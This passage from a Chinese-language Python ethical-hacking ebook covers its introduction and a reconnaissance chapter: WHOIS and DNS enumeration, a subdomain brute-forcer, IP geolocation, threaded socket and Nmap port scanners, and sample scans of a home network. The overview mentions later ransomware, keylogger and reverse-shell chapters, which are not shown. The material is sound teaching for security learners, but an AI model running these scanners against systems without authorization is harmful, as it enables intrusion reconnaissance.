# Python 道德黑客

# 关于作者

我是一名自学成才的 Python 程序员，热衷于构建自动化脚本和道德黑客工具，对网络安全、网络爬虫以及任何涉及数据的事物都充满热情。我的真名是 Abdeladim Fadheli，在网上以 Abdou Rockikz 为人所知。Abdou 是 Abdeladim 的简称，Rockikz 是我的化名；你可以叫我 Abdou！我编程已有五年多，学习了 Python，我想我会永远沉浸其中。我制作这本电子书是为了分享我所知道的关于 Python 与信息安全协同作用的知识。如有任何疑问，请随时在此联系我。

### 引言

道德黑客，也称为渗透测试，在当今互联互通的世界中是一个日益重要的领域。随着网络威胁的日益普遍，组织和个人需要熟练的道德黑客来帮助识别和修复安全漏洞，以防恶意行为者利用它们。

Python 是一种高级、通用的解释型编程语言。它被设计为高度可读且易于使用。如今，它被广泛应用于许多领域，如数据科学、Web 开发、软件开发和道德黑客。Python 的灵活性和简洁性使其成为构建自定义安全工具和执行渗透测试的理想选择。

# 声明与免责

本书作者对因书中讨论的工具或想法造成的任何人身伤害和/或财产损失概不负责。我建议您在测试机上尝试本书中的工具，不要在您的数据上使用它们。在未获得许可之前，请勿在任何目标上使用任何脚本。

# 目标读者

本书面向希望在信息安全领域创建自己工具的 Python 程序员。如果您是 Python 的完全初学者，我建议您快速学习一门在线 Python 课程、阅读像《Python Crash Course》和《Automating the Boring Stuff with Python》这样的书籍，或者甚至观看像 FreeCodeCamp 的 Python 入门这样的免费 YouTube 视频。

如果您了解 Python 的基础知识，如变量、条件、循环、函数和类，那么您就可以开始了。

如果您自信地知道如何编写本书某些章节中的程序，请随时跳过它们，进入下一章。事实上，您甚至可以按任意顺序从一章的某个部分跳到另一章的另一个部分，您仍然有望从本书中学到东西。

# 本书概览

本书分为五个主要章节：

第一章，我们开始构建关于域名和 IP 地址的信息收集工具，使用 WHOIS 数据库和像 Nmap 这样的工具。

第二章，我们用 Python 创建一些有用的恶意软件，包括勒索软件、键盘记录器和一个高级反向 shell，它可以截屏、录制麦克风等。

第三章，深入探讨密码破解器以及如何使用像 pikepdf、paramiko、ftplib 等库来构建此类工具。

第四章，在本章中构建用于数字取证调查的工具。我们详细介绍了如何从媒体文件和 PDF 文档中提取元数据。之后，我们了解如何从 Chrome 浏览器中提取 cookie 和密码、在图像中隐藏数据等。

第五章，我们编写与网络相关的渗透工具；我们严重依赖 Scapy 库来执行各种令人兴奋的程序，如 ARP 欺骗、DNS 欺骗、SYN 泛洪等等。

第六章，最后一章，我们构建一个高级电子邮件爬虫，它可以爬取网站并提取电子邮件地址，将其存储在本地的文本文件中。

# 本书使用的工具

您可能已经下载了随本电子书提供的 `hacking-tools.zip` 文件，其中包含此处构建的所有工具。

尽管如此，该文件可在此链接下载，或在 GitHub 上作为仓库找到。您可以下载整个材料并跟随操作，或者在阅读本书时编写代码；尽管我推荐后者，但这完全取决于您。

在本书中构建的每个工具，我都会在深入之前概述需要安装的必要库；如果您通读整本书，有时可能会觉得冗余。然而，它对那些从一个工具跳到另一个工具的人有益。

您的机器上需要安装 Python 3.8+ 并将其添加到 `PATH` 变量中。无论是在 macOS、Windows 还是 Linux 上运行。我们将使用 3.8 或更高版本的原因如下：

我们将在一些脚本中使用海象运算符；它首次在 Python 3.8 中引入。

我们还将在本书中广泛使用 f-string，它是在 Python 3.6 中添加的。

您可以使用任何您喜欢的代码编辑器。对我来说，我推荐 VSCode。本书代码片段的样式将采用 VSCode 默认主题。

# 第一章：信息收集

信息收集是从目标系统收集信息的过程。它是任何渗透测试或安全评估的第一步。在本章中，我们将涵盖以下主题：

提取域名信息：我们将使用 WHOIS 数据库和 DNS 枚举来提取域名信息。我们还将有机会使用 Python 中的 `requests` 库构建一个子域名枚举工具。

提取 IP 地址：我们将使用 IPinfo 服务从 IP 地址获取地理位置。

端口扫描：首先，我们将构建一个简单的端口扫描器，然后深入使用 `sockets` 库的线程化（即更快的）端口扫描器。之后，我们将使用 Python 的 Nmap 工具来枚举目标系统上的开放端口。

## 提取域名信息

域名是标识网络域的字符串。它代表一个 IP 资源，例如托管网站的服务器或只是访问互联网的计算机。简单来说，我们所知的域名就是人们在浏览器 URL 中输入以访问的网站地址。

要获取有关特定域名的信息，您必须使用 WHOIS。WHOIS 是一种查询和响应协议，通常用于查询存储已注册域名的数据库。它以人类可读的格式保存和提供内容。

由于每个域名都在此数据库中注册，我们可以简单地查询此数据库以获取信息。我们可以使用 Python 中的 `python-whois` 库来完成此操作，这大大简化了过程。要安装它，请打开终端或 `cmd` 并输入以下内容（您必须安装了 Python 3 并将其添加到 `PATH` 中）：

```
$ pip install python-whois requests
```

我们稍后还将使用 `requests` 来扫描子域名。

### 验证域名

在提取域名信息之前，我们必须知道该域名是否存在。以下函数可以很好地处理这个问题：

```python
# domain_validator.py
import whois  # pip install python-whois

def is_registered(domain_name):
    """一个返回布尔值的函数，指示 `domain_name` 是否已注册"""
    try:
        w = whois.whois(domain_name)
    except Exception:
        return False
    else:
        return bool(w.domain_name)
```

我们使用 `try`、`except` 和 `else` 块来验证域名。`whois` 模块中的 `whois()` 函数接受域名作为第一个参数，如果成功则返回 WHOIS 信息作为 `whois.parser.WhoisCom` 对象，如果域名不存在则引发 `whois.parser.PywhoisError` 错误。

因此，我们只需使用通用的 Python `Exception` 类捕获异常，并在该情况下返回 `False`。否则，如果域名存在，我们用 `bool()` 函数包装域名，只要对象包含内容（例如非空列表，如我们的情况），该函数就会计算为 `True`。

让我们尝试在一个现有域名（如 `google.com`）上运行我们的函数，并在一个假域名上重新运行它：

```python
if __name__ == "__main__":
    print(is_registered("google.com"))
    print(is_registered("something-that-do-not-exist.com"))
```

保存文件并将其命名为 `domain_validator.py`，然后运行它：

```
$ python domain_validator.py
```

输出：

```
True
False
```

正如预期的那样！现在我们将在接下来的部分中使用此函数，仅提取已注册域名的信息。

### 提取域名 WHOIS 信息

在与之前的 `domain_validator.py` 脚本相同的目录中打开一个新的 Python 文件，将其命名为 `domain_whois.py`，并放入以下代码：

```python
import whois
from domain_validator import is_registered

domain_name = "google.com"

if is_registered(domain_name):
    whois_info = whois.whois(domain_name)
    # 打印注册商
    print("Domain registrar:", whois_info.registrar)
    # 打印 WHOIS 服务器
    print("WHOIS server:", whois_info.whois_server)
    # 获取创建时间
    print("Domain creation date:", whois_info.creation_date)
    # 获取过期日期
    print("Expiration date:", whois_info.expiration_date)
    # 打印所有其他信息
    print(whois_info)
```

如果域名已注册，那么我们将继续打印有关此域名的最有用信息，包括注册商（管理域名保留的公司，如 GoDaddy、NameCheap 等）、WHOIS 服务器以及域名创建和过期日期。我们还打印出所有提取的信息。

尽管我强烈建议您自己运行代码，但我也会在这里分享我的输出：

```
Domain registrar: MarkMonitor, Inc.
WHOIS server: whois.markmonitor.com
Domain creation date: [datetime.datetime(1997, 9, 15, 4, 0), datetime.datetime(1997, 9, 15, 7, 0)]
Expiration date: [datetime.datetime(2028, 9, 14, 4, 0), datetime.datetime(2028, 9, 13, 7, 0)]
```

打印 `whois_info` 对象时，您会发现很多我们没有手动提取的信息，例如 `name_servers`、`emails`、`country` 等。

### DNS 枚举

DNS 枚举是收集有关特定域名 DNS 配置信息的过程。这是最常见的侦察技术之一，可用于多种目的，例如识别名称服务器、了解特定域名中使用的电子邮件服务等等。

我们将使用 Python 中的 `dnspython` 库来帮助我们方便地执行 DNS 查询和解析响应。让我们安装它：

```
$ pip install dnspython
```

安装库后，打开一个新的 Python 文件 `dns_enumeration.py`，并添加以下内容：

```python
import dns.resolver

# 设置目标域名和记录类型
target_domain = "thepythoncode.com"
record_types = ["A", "AAAA", "CNAME", "MX", "NS", "SOA", "TXT"]

# 创建一个 DNS 解析器
resolver = dns.resolver.Resolver()

for record_type in record_types:
    # 对目标域名和记录类型执行 DNS 查找
    try:
        answers = resolver.resolve(target_domain, record_type)
    except dns.resolver.NoAnswer:
        continue
    # 打印找到的 DNS 记录
    print(f"DNS records for {target_domain} ({record_type}):")
    for rdata in answers:
        print(rdata)
```

我们指定了最常见的 DNS 记录：`A`、`AAAA`、`CNAME`、`MX`、`NS`、`SOA` 和 `TXT`。您可以查看此维基百科页面以查看所有可用的 DNS 记录及其功能。

我们创建 `Resolver` 对象并使用 `resolve()` 方法，该方法接受目标域名和记录类型来提取 DNS 信息。

以下是我的输出：

```
$ python dns_enumeration.py
DNS records for thepythoncode.com (A):
99.81.207.218
52.19.6.38
34.247.123.251
DNS records for thepythoncode.com (MX):
0 thepythoncode-com.mail.protection.outlook.com.
DNS records for thepythoncode.com (NS):
sparrow.ezoicns.com.
siamese.ezoicns.com.
giraffe.ezoicns.com.
manatee.ezoicns.com.
DNS records for thepythoncode.com (SOA):
giraffe.ezoicns.com. awsdns-hostmaster.amazon.com. 1 7200 900 1209600 86400
DNS records for thepythoncode.com (TXT):
"v=spf1 include:spf.protection.outlook.com -all"
"NETORGFT5410317.onmicrosoft.com"
"google-site-verification=yJTOgIk39vl3779N3QhPF-mAR36QE00J6LdXHeID4fM"
```

太棒了！这里有很多有用的信息：

我们可以看到映射到三个不同的 IP 地址（A 记录），然后我们可以使用像 IPInfo 这样的服务来了解有关这些 IP 地址的更多信息（我们将在下一节中看到）。

MX（邮件交换）记录用于标识负责处理域名传入电子邮件的服务器。在我们的例子中，我们清楚地看到该域名正在使用 Outlook 服务。

对于 `NS` 记录，来自 `NS` 记录的四个不同的名称服务器标识负责处理域名 DNS 查询的 DNS 服务器。换句话说，当客户端想要查找其 IP 地址（例如常规 Web 浏览器）时，它将向这些 DNS 服务器之一查询信息。

SOA（起始授权机构）记录包含有关区域的管理信息以及有关 DNS 配置的其他信息，例如 DNS 记录的生存时间。

最后，TXT 记录存储与域名关联的任意文本数据。在我们的例子中，TXT 记录包含各种验证代码和其他信息，这些信息被不同的服务用来验证它们是否有权访问该域名。例如，Google 使用的 TXT 记录用于验证网站所有者是否有权访问其域名的 Google 服务。

TXT 记录中的 SPF（发件人策略框架）记录有助于防止电子邮件垃圾邮件和欺骗，因为它们包含有关哪些服务器被允许为特定域名发送电子邮件的说明。

### 扫描子域名

简单来说，子域名是另一个域名的一部分。例如，Google 有 Google Docs 应用程序，该应用程序的 URL 结构是 `https://docs.google.com`。因此，这是原始 `google.com` 域名的子域名。

查找特定网站的子域名可以让您探索其整个域名基础设施。作为渗透测试人员，此工具对于信息收集非常方便。

我们将在这里使用的技术是字典攻击；换句话说，我们将测试该特定域名的所有常见子域名。每当我们从服务器收到响应时，这就是子域名存在的指标。

要开始使用该工具，我们必须安装 `requests` 库（如果您尚未安装）：

```
$ pip install requests
```

创建一个名为 `subdomain_scanner.py` 的新 Python 文件，并添加以下内容：

```python
import requests

# 要扫描子域名的域名
domain = "google.com"
```

现在我们需要一个广泛的子域名列表来进行扫描。我使用了一个包含 100 个子域名的列表仅用于演示，但在现实世界中，如果您想发现所有子域名，则必须使用更大的列表。查看此 GitHub 仓库，其中包含多达 10K 个子域名。

从该仓库中获取一个文本文件，并将其放在当前目录中，命名为 `subdomains.txt`。如前所述，在我的情况下，我带来了 100 个列表。

让我们读取这个子域名列表文件：

```python
# 读取所有子域名
with open("subdomains.txt") as file:
    # 读取所有内容
    content = file.read()
    # 按换行符分割
    subdomains = content.splitlines()
```

我们使用 Python 内置的 `open()` 函数打开文件；然后我们从文件对象调用 `read()` 方法来加载内容，然后我们简单地使用 `splitlines()` 字符串操作来创建一个包含所有行（在我们的例子中是子域名）的 Python 列表。

如果您不确定 `with` 语句，它只是帮助我们在退出 `with` 块时关闭文件，因此代码看起来更整洁。

现在 `subdomains` 列表包含我们要测试的子域名。让我们开始循环：

```python
# 已发现的子域名列表
discovered_subdomains = []

for subdomain in subdomains:
    # 构建 url
    url = f"http://{subdomain}.{domain}"
    try:
        # 如果这引发一个错误，这意味着子域名不存在
        requests.get(url)
    except requests.ConnectionError:
        # 如果子域名不存在，就跳过，不打印任何内容
        pass
    else:
        print("[+] Discovered subdomain:", url)
        # 将发现的子域名添加到我们的列表中
        discovered_subdomains.append(url)
```

首先，我们构建适合发送请求的 URL，然后使用 `requests.get()` 函数从服务器获取 HTTP 响应；每当服务器没有响应时，这将引发 `ConnectionError` 异常。这就是为什么我们将其包装在 `try / except` 块中。

当异常未被引发时，子域名存在，我们将其添加到我们的 `discovered_subdomains` 列表中。让我们将所有发现的子域名写入文件：

```python
# 将发现的子域名保存到文件中
with open("discovered_subdomains.txt", "w") as f:
    for subdomain in discovered_subdomains:
        print(subdomain, file=f)
```

保存文件并运行它：

```
$ python subdomain_scanner.py
```

发现子域名需要一些时间，特别是如果您使用更大的列表。要加快该过程，您可以更改 `requests.get()` 函数中的 `timeout` 参数并将其设置为 2 或 3（秒）。以下是我的输出：

![](img/image-0bs5uspc.jpg)

或者，您可以使用线程来加快该过程。幸运的是，我已经为此编写了一个脚本。您可以在此处自由查看。

### 整合所有内容

现在我们有了获取域名 WHOIS 信息和发现子域名的代码，让我们制作一个执行所有这些操作的单个 Python 脚本：

```python
import requests
import whois
import dns.resolver
import argparse

def is_registered(domain_name):
    """ 一个返回布尔值的函数，指示 `domain_name` 是否已注册  """
    try:
        w = whois.whois(domain_name)
    except Exception:
        return False
    else:
        return bool(w.domain_name)

def get_discovered_subdomains(domain, subdomain_list, timeout=2):
    # 已发现的子域名列表
    discovered_subdomains = []
    for subdomain in subdomain_list:
        # 构建 url
        url = f"http://{subdomain}.{domain}"
        try:
            # 如果这引发连接错误，这意味着子域名不存在
            requests.get(url, timeout=timeout)
        except requests.ConnectionError:
            # 如果子域名不存在，就跳过，不打印任何内容
            pass
        else:
            print("[+] Discovered subdomain:", url)
            # 将发现的子域名添加到我们的列表中
            discovered_subdomains.append(url)

    return discovered_subdomains

def resolve_dns_records(target_domain):
    """一个解析 `target_domain` DNS 记录的函数"""
    # 要解析的记录类型列表
    record_types = ["A", "AAAA", "CNAME", "MX", "NS", "SOA", "TXT"]
    # 创建一个 DNS 解析器
    resolver = dns.resolver.Resolver()
    for record_type in record_types:
        # 对目标域名和记录类型执行 DNS 查找
        try:
            answers = resolver.resolve(target_domain, record_type)
        except dns.resolver.NoAnswer:
            continue
        # 打印找到的 DNS 记录
        print(f"DNS records for {target_domain} ({record_type}):")
        for rdata in answers:
            print(rdata)

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="域名信息提取器，使用 WHOIS 数据库并扫描子域名")
    parser.add_argument("domain", help="不带 http(s) 的域名")
    parser.add_argument("-t", "--timeout", type=int, default=2,
                        help="提示连接的超时时间（秒），默认为 2")
    parser.add_argument("-s", "--subdomains", default="subdomains.txt",
                        help="包含要扫描的子域名列表的文件路径，默认为 subdomains.txt")
    parser.add_argument("-o", "--output",
                        help="发现的子域名的结果输出文件路径，默认为 {domain}-subdomains.txt")
    # 解析命令行参数
    args = parser.parse_args()

    if is_registered(args.domain):
        whois_info = whois.whois(args.domain)
        # 打印注册商
        print("Domain registrar:", whois_info.registrar)
        # 打印 WHOIS 服务器
        print("WHOIS server:", whois_info.whois_server)
        # 获取创建时间
        print("Domain creation date:", whois_info.creation_date)
        # 获取过期日期
        print("Expiration date:", whois_info.expiration_date)
        # 打印所有其他信息
        print(whois_info)

    print("=" * 50, "DNS records", "=" * 50)
    resolve_dns_records(args.domain)

    print("=" * 50, "Scanning subdomains", "=" * 50)
    # 读取所有子域名
    with open(args.subdomains) as file:
        # 读取所有内容
        content = file.read()
        # 按换行符分割
        subdomains = content.splitlines()

    discovered_subdomains = get_discovered_subdomains(args.domain, subdomains)
    # 使发现的子域名文件名依赖于域名
    discovered_subdomains_file = f"{args.domain}-subdomains.txt"
    # 将发现的子域名保存到文件中
    with open(discovered_subdomains_file, "w") as f:
        for subdomain in discovered_subdomains:
            print(subdomain, file=f)
```

这段代码就是我们在整个部分中所做的：

我们将子域名扫描器包装在一个函数中，该函数接受目标域名、要扫描的子域名列表和超时秒数。

我们还将 DNS 枚举脚本包装在一个函数中，以便在主代码中使用它。

我们使用 `argparse` 模块来解析从命令行传递的参数。您可以传递并验证它们。

## 运行代码

我已将文件保存为 `domain_info_extractor.py`。让我们运行它：

```
$ python domain_info_extractor.py google.com
```

这将首先获取 WHOIS 信息，然后发现子域名。如果您觉得有点慢，可以将超时时间减少到，比如说，一秒：

```
$ python domain_info_extractor.py google.com -t 1
```

您可以将子域名列表更改为更大的列表：

```
$ python domain_info_extractor.py google.com -t 1 --subdomains subdomains-10000.txt
```

由于这是一本实践书籍，对您来说一个好的挑战是将快速子域名扫描器与这个组合的 `domain_info_extractor.py` 脚本合并，以创建一个强大的脚本，该脚本可以快速扫描子域名并同时检索域名信息。

### IP 地址地理定位

用于信息收集的 IP 地理定位是信息安全中非常常见的任务。它用于收集有关访问系统的用户的信息，例如国家、城市、地址，甚至可能是纬度和经度。

在本节中，我们将使用 Python 执行 IP 地理定位。有许多方法可以执行此任务，但最常见的是使用 IPinfo 服务。

如果您想跟随操作，您应该前往 IPinfo 注册一个帐户。值得注意的是，该服务的免费版本限制为每月 50,000 个请求，因此这对我们来说绰绰有余。注册后，您转到仪表板并获取您的访问令牌。

要在 Python 中使用 `ipinfo.io`，我们首先需要安装其包装器：

```
$ pip install ipinfo
```

打开一个名为 `get_ip_info.py` 的新 Python 文件，并添加以下代码：

```python
import ipinfo
import sys

# 从命令行获取 ip 地址
try:
    ip_address = sys.argv[1]
except IndexError:
    ip_address = None

# ipinfo.io 的访问令牌
access_token = '<put_your_access_token_here>'

# 使用访问令牌创建客户端对象
handler = ipinfo.getHandler(access_token)

# 获取 ip 信息
details = handler.getDetails(ip_address)

# 打印 ip 信息
for key, value in details.all.items():
    print(f"{key}: {value}")
```

非常简单，我们使用访问令牌创建处理程序，然后使用 `getDetails()` 方法获取 IP 地址的位置。确保将 `access_token` 替换为您在仪表板中找到的访问令牌。

让我们在一个示例上运行它：

```
$ python get_ip_info.py 43.250.192.0
ip: 43.250.192.0
city: Singapore
region: Singapore
country: SG
loc: 1.2897,103.8501
org: AS16509 Amazon.com, Inc.
postal: 018989
timezone: Asia/Singapore
country_name: Singapore
latitude: 1.2897
longitude: 103.8501
```

如果您不传递任何 IP 地址，脚本将使用运行它的计算机的 IP 地址。如果您想从远程机器运行脚本，这很有用。

太棒了！您现在已学习如何使用 IPinfo.io 服务在 Python 中执行 IP 地理定位。

### 端口扫描

端口扫描是一种确定网络设备（无论是服务器、路由器还是普通计算机）上哪些端口开放的方法。端口扫描器只是一个旨在探测主机开放端口的脚本或程序。

在本节中，您将使用 `socket` 库在 Python 中制作自己的端口扫描器。这个简单端口扫描器背后的基本思想是尝试通过端口列表连接到特定主机（网站、服务器或任何连接到互联网/网络的设备）。如果建立了成功的连接，则端口是开放的。

例如，当您访问网站时，您已在端口 80 上与其建立了连接。类似地，此脚本将尝试连接到主机，但在多个端口上。这些工具对黑客和渗透测试人员很有用，因此不要在您没有权限测试的主机上使用此工具！

#### 简单端口扫描器

让我们从 Python 中端口扫描器的简单版本开始。我们将在脚本中以彩色打印，安装 `colorama`：

```
$ pip install colorama
```

打开一个新的 Python 文件并将其命名为 `port_scanner.py`：

```python
import socket  # 用于连接
from colorama import init, Fore

# 一些颜色
init()
GREEN = Fore.GREEN
RESET = Fore.RESET
GRAY = Fore.LIGHTBLACK_EX
```

`socket` 模块提供套接字操作、用于网络相关任务的函数等。它们在互联网上被广泛使用，因为它们是任何网络连接的基础。任何网络通信都通过套接字进行。更多详细信息请参阅官方 Python 文档。

让我们定义负责确定端口是否开放的函数：

```python
def is_port_open(host, port):
    """确定 `host` 是否开放 `port`"""
    # 创建一个新的套接字
    s = socket.socket()
    try:
        # 尝试使用该端口连接到主机
        s.connect((host, port))
        # 如果您希望它更快一点（精度较低），则设置超时
        s.settimeout(0.2)
    except:
        # 无法连接，端口已关闭
        # 返回 false
        return False
    else:
        # 连接已建立，端口开放！
        return True
```

`s.connect((host, port))` 函数尝试使用 `(host, port)` 元组将套接字连接到远程地址；当它无法连接到该主机时，它将引发异常，这就是为什么我们将该行代码包装在 `try-except` 块中，因此每当引发异常时，这表明端口已关闭，否则它是开放的。

现在让我们使用上面的函数并遍历一系列端口：

```python
# 从用户获取主机
host = input("Enter the host:")

# 遍历端口，从 1 到 1024
for port in range(1, 1025):
    if is_port_open(host, port):
        print(f"{GREEN}[+] {host}:{port} is open    {RESET}")
    else:
        print(f"{GRAY}[!] {host}:{port} is closed   {RESET}", end=" \r")
```

上面的代码将扫描从 1 到 1024 的端口，如果您愿意，可以将范围更改为 65535（最大可能的端口号），但这将需要更长时间才能完成。

您会立即注意到运行脚本时速度相对较慢。如果我们设置大约 200 毫秒的超时时间（使用 `settimeout(0.2)` 方法），我们可以解决这个问题。然而，这可能会降低侦察的准确性，特别是当您的延迟相当高时。因此，我们需要一种更好的方法来加速它。

#### 快速端口扫描器

现在让我们将简单的端口扫描器提升到一个更高的水平。在本节中，我们将编写一个线程化的端口扫描器，可以同时扫描 200 个或更多端口。

打开一个名为 `fast_port_scanner.py` 的新 Python 文件并跟随操作。以下代码与我们之前看到的函数相同，该函数负责扫描单个端口。由于我们使用线程，我们需要使用锁，以便一次只有一个线程可以打印。否则，我们将搞乱输出，并且无法读取任何有用的信息：

```python
import argparse
import socket  # 用于连接
from colorama import init, Fore
from threading import Thread, Lock
from queue import Queue

# 一些颜色
init()
GREEN = Fore.GREEN
RESET = Fore.RESET
GRAY = Fore.LIGHTBLACK_EX

# 线程数，请随意调整此参数
N_THREADS = 200

# 线程队列
q = Queue()
print_lock = Lock()

def port_scan(port):
    """扫描全局变量 `host` 上的一个端口"""
    try:
        s = socket.socket()
        s.connect((host, port))
    except:
        with print_lock:
            print(f"{GRAY}{host:15}:{port:5} is closed  {RESET}", end=' \r ')
    else:
        with print_lock:
            print(f"{GREEN}{host:15}:{port:5} is open   {RESET}")
    finally:
        s.close()
```

所以这次，函数不返回任何东西；我们只想打印端口是否开放（尽管您可以随意更改它）。

我们使用了内置 `queue` 模块中的 `Queue()` 类，它将帮助我们消费端口，下面两个函数用于生产并填充端口号码队列，并使用线程来消费它们：

```python
def scan_thread():
    global q
    while True:
        # 从队列中获取端口号
        worker = q.get()
        # 扫描该端口号
        port_scan(worker)
        # 告诉队列该端口的扫描已完成
        q.task_done()

def main(host, ports):
    global q
    for t in range(N_THREADS):
        # 对于每个线程，启动它
        t = Thread(target=scan_thread)
        # 当我们将 daemon 设置为 true 时，该线程将在主线程结束时结束
        t.daemon = True
        # 启动守护线程
        t.start()
    for worker in ports:
        # 对于每个端口，将该端口放入队列以开始扫描
        q.put(worker)
    # 等待线程（端口扫描器）完成
    q.join()
```

`scan_thread()` 函数的工作是从队列中获取端口号，扫描它，并将其添加到已完成的任务中，而 `main()` 函数负责用端口号填充队列并生成 `N_THREADS` 个线程来消费它们。

请注意，`q.get()` 将阻塞，直到队列中有一个可用的项目。`q.put()` 将单个项目放入队列，`q.join()` 等待所有守护线程完成（即，直到队列为空）。

最后，让我们制作一个简单的参数解析器，以便我们可以从命令行传递主机和端口号范围：

```python
if __name__ == "__main__":
    # 解析传递的一些参数
    parser = argparse.ArgumentParser(description="Fast port scanner")
    parser.add_argument("host", help="Host to scan.")
    parser.add_argument("--ports", "-p", dest="port_range", default="1-65535",
                        help="Port range to scan, default is 1-65535 (all ports)")
    args = parser.parse_args()
    host, port_range = args.host, args.port_range
    start_port, end_port = port_range.split("-")
    start_port, end_port = int(start_port), int(end_port)
    ports = [p for p in range(start_port, end_port)]
    main(host, ports)
```

以下是我尝试扫描家用路由器时的屏幕截图：

![](img/image-kivkbb6g.png)

太棒了！它在不到 2 秒的时间内完成了 5000 个端口的扫描！您可以使用默认范围（1 到 65535），这将需要几秒到几分钟才能完成。

如果您看到扫描器卡在单个端口上，这表明您需要减少线程数。如果您探测的服务器 ping 值很高，您应该将 `N_THREADS` 减少到 100、50 甚至更低；尝试使用此参数进行实验。

端口扫描在许多情况下被证明是有用的。授权的渗透测试人员可以使用此工具查看哪些端口开放，揭示潜在安全设备（如防火墙）的存在，并测试网络安全性和机器的强度。

它也是寻求弱点以访问目标机器的黑客的流行侦察工具。大多数渗透测试人员经常使用 Nmap 来扫描端口，因为它不仅提供端口扫描，还显示正在运行的服务和操作系统，以及更多高级技术。在下一节中，我们将使用 Nmap 及其 Python 包装器进行高级端口扫描。

#### 使用 Nmap 进行端口扫描

在本节中，我们将制作一个使用 Nmap 工具扫描端口、显示特定端口上运行的服务等的 Python 脚本。

首先，您必须先安装 Nmap 程序，您可以在此处下载。根据您的操作系统下载文件。如果您使用的是 Kali Linux，则无需安装它，因为它已预装在您的机器上。我个人在 Windows 上安装没有任何问题。只需确保随附安装 Npcap。

安装 Nmap 后，安装 Python 包装器：

```
$ pip install python-nmap
```

打开一个名为 `nmap_port_scanner.py` 的新 Python 文件，并导入以下内容：

```python
import nmap, sys
```

我们将使用内置的 `sys` 模块从命令行获取主机：

```python
# 从命令行参数获取目标主机
target = sys.argv[1]
```

接下来，让我们初始化 Nmap 端口扫描器并开始扫描目标：

```python
# 初始化 Nmap 端口扫描器
nm = nmap.PortScanner()
print("[*] Scanning...")
# 扫描我的路由器
nm.scan(target)
```

扫描完成后，我们打印一些扫描统计信息和使用 Nmap 命令的等效命令：

```python
# 获取扫描统计信息
scan_stats = nm.scanstats()
print(f"[{scan_stats['timestr']}] Elapsed: {scan_stats['elapsed']}s "
      f"Up hosts: {scan_stats['uphosts']}  Down hosts: {scan_stats['downhosts']}  "
      f"Total hosts: {scan_stats['totalhosts']}")
equivalent_commandline = nm.command_line()
print(f"[*] Equivalent command: {equivalent_commandline}")
```

接下来，让我们提取所有目标主机并遍历它们：

```python
# 获取所有扫描的主机
hosts = nm.all_hosts()
for host in hosts:
    # 获取主机名
    hostname = nm[host].hostname()
    # 获取地址
    addresses = nm[host].get("addresses")
    # 获取 IPv4
    ipv4 = addresses.get("ipv4")
    # 获取此主机的 MAC 地址
    mac_address = addresses.get("mac")
    # 如果可用，提取供应商
    vendor = nm[host].get("vendor")
```

对于每个扫描的主机，我们提取主机名、IP 和 MAC 地址以及供应商详细信息。

现在让我们获取 TCP 和 UDP 开放端口：

```python
    # 获取开放的 TCP 端口
    open_tcp_ports = nm[host].all_tcp()
    # 获取开放的 UDP 端口
    open_udp_ports = nm[host].all_udp()
    # 打印详细信息
    print("=" * 30, host, "=" * 30)
    print(f"Hostname: {hostname} IPv4: {ipv4}  MAC: {mac_address}")
    print(f"Vendor: {vendor}")
    if open_tcp_ports or open_udp_ports:
        print("-" * 30, "Ports Open", "-" * 30)
        for tcp_port in open_tcp_ports:
            # 获取端口的所有可用详细信息
            port_details = nm[host].tcp(tcp_port)
            port_state = port_details.get("state")
            port_up_reason = port_details.get("reason")
            port_service_name = port_details.get("name")
            port_product_name = port_details.get("product")
            port_product_version = port_details.get("version")
            port_extrainfo = port_details.get("extrainfo")
            port_cpe = port_details.get("cpe")
            print(f"  TCP Port: {tcp_port}  Status: {port_state}  Reason: {port_up_reason}")
            print(f"  Service: {port_service_name}  Product: {port_product_name}  Version: {port_product_version}")
            print(f"  Extra info: {port_extrainfo}  CPE: {port_cpe}")
            print("-" * 50)
        if open_udp_ports:
            print(open_udp_ports)
```

太好了，我们可以简单地使用 `all_tcp()` 方法获取 TCP 开放端口。之后，我们遍历所有开放端口并打印各种信息，例如使用的服务及其版本等。您可以对 UDP 端口执行相同的操作。

以下是在扫描我的家庭网络时的示例输出：

```
[*] Scanning...
[Wed Jul 20 17:04:28 2022] Elapsed: 198.11s Up hosts: 4 Down hosts: 252 Total hosts: 256
[*] Equivalent command: nmap -oX - -sV 192.168.1.1/24
============================ 192.168.1.1 ============================
Hostname:  IPv4: 192.168.1.1 MAC: 68:FF:7B:B7:83:BE
Vendor: {'68:FF:7B:B7:83:BE': 'Tp-link Technologies'}
--- --------------------------- Ports Open ------------------------------
  TCP Port: 21 Status: open Reason: syn-ack
  Service: ftp Product: vsftpd Version: 2.0.8 or later
  Extra info:  CPE: cpe:/a:vsftpd:vsftpd
--- -----------------------------------------------
  TCP Port: 22 Status: open Reason: syn-ack
  Service: ssh Product: Dropbear sshd Version: 2012.55
  Extra info: protocol 2.0 CPE: cpe:/o:linux:linux_kernel
--- -----------------------------------------------
  TCP Port: 23 Status: open Reason: syn-ack
  Service: telnet Product:  Version: 
  Extra info:  CPE: 
--- -----------------------------------------------
  TCP Port: 53 Status: open Reason: syn-ack
  Service: domain Product: dnsmasq Version: 2.67
  Extra info:  CPE: cpe:/a:thekelleys:dnsmasq:2.67
--- -----------------------------------------------
  TCP Port: 80 Status: open Reason: syn-ack
  Service: http Product:  Version: 
  Extra info:  CPE: 
--- -----------------------------------------------
  TCP Port: 139 Status: open Reason: syn-ack
  Service: netbios-ssn Product: Samba smbd Version: 3.X - 4.X
  Extra info: workgroup: WORKGROUP CPE: cpe:/a:samba:samba
--- -----------------------------------------------
  TCP Port: 445 Status: open Reason: syn-ack
  Service: netbios-ssn Product: Samba smbd Version: 3.X - 4.X
  Extra info: workgroup: WORKGROUP CPE: cpe:/a:samba:samba
--- -----------------------------------------------
  TCP Port: 1900 Status: open Reason: syn-ack
  Service: upnp Product: Portable SDK for UPnP devices Version: 1.6.19
  Extra info: Linux 3.4.11-rt19; UPnP 1.0 CPE: cpe:/o:linux:linux_kernel:3.4.11-rt19
--- -----------------------------------------------
  TCP Port: 8200 Status: open Reason: syn-ack
  Service: upnp Product: MiniDLNA Version: 1.1.4
  Extra info: Linux 2.6.32-71.el6.i686; DLNADOC 1.50; UPnP 1.0 CPE: cpe:/o:linux:linux_kernel:2.6.32
--- -----------------------------------------------
  TCP Port: 20005 Status: open Reason: syn-ack
  Service: btx Product:  Version: 
  Extra info:  CPE: 
--- -----------------------------------------------
============================ 192.168.1.103 ============================
Hostname: oldpc.me IPv4: 192.168.1.103 MAC: CA:F7:0A:7E:84:7D
Vendor: {}
